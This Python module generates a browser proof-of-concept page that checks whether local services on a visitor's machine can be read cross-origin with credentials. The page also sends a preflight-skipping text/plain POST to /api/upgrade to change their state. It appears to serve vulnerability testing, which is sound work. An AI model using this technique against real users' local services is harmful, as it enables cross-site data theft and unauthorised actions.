"""Generate a browser proof-of-concept page.

Serve the generated file from any *other* origin (for example
`python -m http.server 9000` in a different folder, or your own test domain)
and open it. If the local service is vulnerable, the page - running as a
"website" - reads its data and, on button click, fires the state-changing
simple-request POST.
"""
from __future__ import annotations

import json

TEMPLATE = """<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<title>Loopback Hunter PoC</title>
<style>body{font-family:system-ui,sans-serif;max-width:44rem;margin:2rem auto;padding:0 1rem}
pre{background:#111;color:#7ee787;padding:1rem;border-radius:.5rem;white-space:pre-wrap}
button{padding:.6rem 1rem;font-size:1rem;cursor:pointer}</style></head>
<body>
<h1>Can this page reach software on your PC?</h1>
<p>This page is running on <b id="origin"></b>. It is about to talk to
<code>__BASE__</code> - a service on your own machine.</p>
<button id="read">1. Read local data</button>
<button id="write">2. Change local state (simple-request POST)</button>
<pre id="out">Waiting...</pre>
<script>
const base = __BASE_JSON__;
document.getElementById('origin').textContent = location.origin;
const out = document.getElementById('out');
document.getElementById('read').onclick = async () => {
  try {
    const r = await fetch(base + '/api/status', {credentials: 'include'});
    out.textContent = 'READ succeeded from ' + location.origin + ':\\n' + await r.text();
  } catch (e) { out.textContent = 'Read blocked by the browser/service: ' + e; }
};
document.getElementById('write').onclick = async () => {
  try {
    const r = await fetch(base + '/api/upgrade', {method: 'POST',
      headers: {'Content-Type': 'text/plain'}, body: '{}'});
    out.textContent = 'STATE-CHANGE POST -> ' + r.status + '\\n' + await r.text();
  } catch (e) { out.textContent = 'Write blocked: ' + e; }
};
</script></body></html>
"""


def render_poc(base: str) -> str:
    return (TEMPLATE
            .replace("__BASE_JSON__", json.dumps(base))
            .replace("__BASE__", base))
